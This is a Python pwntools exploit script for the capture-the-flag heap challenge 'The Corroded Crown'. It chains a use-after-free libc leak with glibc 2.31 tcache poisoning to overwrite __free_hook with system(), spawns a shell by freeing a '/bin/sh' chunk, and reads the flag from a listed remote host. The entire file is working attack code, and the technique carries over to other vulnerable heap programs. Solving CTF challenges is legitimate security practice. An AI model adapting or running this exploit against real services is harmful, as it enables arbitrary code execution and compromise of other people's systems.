#!/usr/bin/env python3
"""The Corroded Crown: glibc 2.31 UAF leak + tcache poisoning."""

from pathlib import Path

from pwn import ELF, args, context, log, p64, process, remote, u64


TARGET_DIR = Path("/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/challenge")
BINARY = TARGET_DIR / "corroded_crown"
GLIBC_DIR = TARGET_DIR / "glibc"
LOADER = GLIBC_DIR / "ld-linux-x86-64.so.2"
LIBC_PATH = GLIBC_DIR / "libc.so.6"

HOST = "154.57.164.71"
PORT = 31921

# Calibrated from a stale Inspect leak against this exact bundled libc.
# A zero value is accepted only in local mode, where /proc/<pid>/maps supplies
# the base and the script prints the observed delta for evidence.
UNSORTED_FD_OFFSET = 0x1ECBE0

MENU = b"> "
LARGE_SIZE = 0x500
GUARD_SIZE = 0x20
TCACHE_SIZE = 0x80

context.binary = ELF(str(BINARY), checksec=False)
libc = ELF(str(LIBC_PATH), checksec=False)
context.log_level = "debug" if args.DEBUG else "info"


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process(
        [str(LOADER), "--library-path", str(GLIBC_DIR), str(BINARY)],
        cwd=str(TARGET_DIR),
    )


def forge(io, index, size):
    io.sendlineafter(MENU, b"1")
    io.sendlineafter(b"(index): ", str(index).encode())
    io.sendlineafter(b"(size): ", str(size).encode())


def inscribe(io, index, data):
    io.sendlineafter(MENU, b"2")
    io.sendlineafter(b"(index): ", str(index).encode())
    io.recvuntil(b"bytes):\n")
    io.send(data)
    io.recvuntil(b"[+] The inscription has been pressed into the metal.")


def inspect(io, index, size):
    io.sendlineafter(MENU, b"3")
    io.sendlineafter(b"(index): ", str(index).encode())
    io.recvuntil(f"[*] Relic [{index}]: ".encode())
    leaked = io.recvn(size)
    io.recvn(1)  # putchar newline
    return leaked


def destroy(io, index):
    io.sendlineafter(MENU, b"4")
    io.sendlineafter(b"(index): ", str(index).encode())
    io.recvuntil(b"[!] The relic crumbles to ash. The mark lingers.")


def trigger_destroy(io, index):
    """Trigger the hooked free without waiting for Destroy to return."""
    io.sendlineafter(MENU, b"4")
    io.sendlineafter(b"(index): ", str(index).encode())


def local_libc_base(pid):
    maps = Path(f"/proc/{pid}/maps").read_text().splitlines()
    candidates = [
        line
        for line in maps
        if str(LIBC_PATH) in line and line.split()[2] == "00000000"
    ]
    if len(candidates) != 1:
        raise RuntimeError(f"could not uniquely locate bundled libc mapping: {candidates}")
    return int(candidates[0].split("-", 1)[0], 16)


def exploit(io):
    # Keep a small allocated guard after the large chunk so free cannot merge
    # the large chunk into the top chunk.
    forge(io, 0, LARGE_SIZE)
    forge(io, 1, GUARD_SIZE)
    destroy(io, 0)
    large_uaf = inspect(io, 0, LARGE_SIZE)
    arena_fd = u64(large_uaf[:8])
    arena_bk = u64(large_uaf[8:16])
    log.success(f"unsorted fd leak: {arena_fd:#x}")
    log.info(f"unsorted bk leak: {arena_bk:#x}")

    if args.REMOTE:
        if UNSORTED_FD_OFFSET == 0:
            raise RuntimeError("set verified UNSORTED_FD_OFFSET before remote use")
        libc.address = arena_fd - UNSORTED_FD_OFFSET
    else:
        mapped_base = local_libc_base(io.pid)
        observed_delta = arena_fd - mapped_base
        log.success(f"mapped libc base: {mapped_base:#x}")
        log.success(f"observed unsorted fd delta: {observed_delta:#x}")
        if UNSORTED_FD_OFFSET not in (0, observed_delta):
            raise RuntimeError(
                f"configured delta {UNSORTED_FD_OFFSET:#x} != observed {observed_delta:#x}"
            )
        libc.address = mapped_base

    system = libc.sym["system"]
    free_hook = libc.sym["__free_hook"]
    poison_target = free_hook - 8
    if poison_target & 0xF:
        raise RuntimeError(f"poison target is not 16-byte aligned: {poison_target:#x}")
    log.success(f"libc base: {libc.address:#x}")
    log.info(f"system: {system:#x}")
    log.info(f"__free_hook: {free_hook:#x}")
    log.info(f"aligned poison target: {poison_target:#x}")

    # Two entries are required: tcache count must remain nonzero after the
    # first allocation so the second allocation consumes the poisoned head.
    log.info("tcache stage: allocate two chunks")
    forge(io, 2, TCACHE_SIZE)
    forge(io, 3, TCACHE_SIZE)
    log.info("tcache stage: free both chunks")
    destroy(io, 2)
    destroy(io, 3)
    log.info("tcache stage: overwrite head fd")
    inscribe(io, 3, p64(poison_target))
    log.info("tcache stage: consume real head")
    forge(io, 4, TCACHE_SIZE)
    log.info("tcache stage: allocate poisoned target")
    forge(io, 5, TCACHE_SIZE)
    log.info("hook stage: write system")
    inscribe(io, 5, b"A" * 8 + p64(system))

    log.info("trigger stage: create /bin/sh chunk")
    forge(io, 6, GUARD_SIZE)
    inscribe(io, 6, b"/bin/sh\x00")
    log.info("trigger stage: destroy /bin/sh chunk")
    trigger_destroy(io, 6)


def verify_shell(io):
    marker = b"CORRODED_CROWN_PWNED"
    io.sendline(b"echo " + marker)
    output = io.recvuntil(marker, timeout=5)
    if marker not in output:
        raise RuntimeError(f"local shell marker missing: {output!r}")
    log.success("local deterministic shell marker observed")
    io.sendline(b"exit")


def get_remote_flag(io):
    io.sendline(b"cat flag* 2>/dev/null; cat /flag* 2>/dev/null")
    output = io.recvrepeat(3)
    log.info(f"remote shell output: {output!r}")
    return output


def main():
    io = start()
    exploit(io)
    if args.REMOTE:
        output = get_remote_flag(io)
        print(output.decode(errors="replace"))
    else:
        verify_shell(io)
    io.close()


if __name__ == "__main__":
    main()
